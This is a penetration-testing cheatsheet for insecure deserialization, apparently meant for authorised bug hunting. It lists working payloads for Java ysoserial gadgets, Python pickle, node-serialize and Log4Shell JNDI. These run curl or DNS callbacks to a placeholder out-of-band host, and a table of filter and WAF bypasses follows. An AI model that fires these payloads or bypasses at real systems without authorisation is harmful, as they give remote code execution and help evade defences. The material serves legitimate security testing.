<!-- Original hiroX cheatsheet. Sources: PayloadsAllTheThings (MIT), Claude-BugHunter (CC BY 4.0). Payload strings preserved; prose original. -->
# Insecure deserialization payload cheatsheet

## When to use

Serialized bytes crossing a trust boundary: Java `rO0AB` blobs, PHP `O:` strings,
Python pickle, .NET ViewState, Ruby Marshal, node-serialize, and JNDI lookups in
any header or field. Treat a serializer sink as critical until proven otherwise,
and probe with DNS before any execution payload.

## Contexts and signals

| Context | What to try | What proves it |
|---|---|---|
| Java body or cookie | URLDNS payload with a unique host | DNS hit from the target |
| Java RCE proof | CommonsCollections or Spring gadget | Computed marker or `id` output |
| PHP object injection | `phpggc` chain in a cookie or field | File write or command callback |
| Python pickle | `__reduce__` with a DNS or HTTP URL | Callback from target |
| .NET ViewState | Ysoserial.net with a known or leaked key | Worker command execution |
| Ruby Marshal | Documented Gem gadget chain | Callback or file touch |
| Node node-serialize | `_$$ND_FUNC$$_` IIFE in JSON | Callback |
| Log4Shell style | `${jndi:dns://bf71337.oob.example/a}` | DNS hit from the JVM |

## Canary

Start with Java URLDNS at `bf71337.oob.example`: it proves deserialization
without code execution. For execution proof use a computed marker such as
`printf bf71337$((6*7))`, never a literal token that could be reflection.

## Minimal payloads

```sh
java -jar ysoserial.jar URLDNS 'http://bf71337.oob.example' | base64 -w0
java -jar ysoserial.jar CommonsCollections6 'curl http://bf71337.oob.example/x'
```

```php
O:8:"stdClass":1:{s:4:"test";s:5:"value";}
```

```python
class E:
    def __reduce__(self):
        return (__import__("os").system, ("curl http://bf71337.oob.example/x",))
import pickle; print(pickle.dumps(E()).hex())
```

```text
{"rce":"_$$ND_FUNC$$_function(){require('child_process').exec('curl http://bf71337.oob.example/')}()"}
```

ViewState and JNDI use a key plus a gadget, or `${jndi:dns://bf71337.oob.example/a}` in a parsed field.

## Encoding and bypasses

| Blocked | Variant |
|---|---|
| base64 filter | raw bytes with `application/x-java-serialized-object` |
| header inspection | gzip the serialized body |
| CommonsCollections filter | another gadget family |
| PHP `unserialize` absent | `phar://` metadata reached by a filesystem call |
| pickle protocol filter | protocol 0 through 5 variants |
| ViewState MAC | recover machineKey, then sign |
| JNDI keyword filter | `${lower:jndi:...}` style nesting |
| signature or WAF | chunked transfer, encoding changes |

## Confirmation

A DNS or HTTP hit to your unique path proves the sink was reached. RCE proof is
a computed marker, command output, or a second callback carrying target data.
Control: a benign object, or the real token, must produce no callback.

## False positives and traps

1. A string looks like `rO0` or `O:` but is stored or displayed, never parsed.
2. A callback can come from a prefetcher, scanner, or SSRF; correlate source and path.
3. A `ClassNotFound` error proves the parser was reached, not RCE.
4. A gadget chain can fail on a library version; failure is not proof of safety.
5. URLDNS proves DNS resolution only; do not claim command execution from it.
6. Public chains may write files or spawn shells; use DNS and `id` proofs.

## Write-back

```bash
hx coverage set --class deserialization --shape '<shape>' --identity <identity> \
  --verdict tested|blocked|not_applicable|partial --evidence '<path>' --note '<what died>'
```

A new endpoint goes to `hx op add --method <M> --url '<URL>' --auth <identity>`.
Medium or above: `hx finding add ...` then `hx report new --finding <F-ID>`.
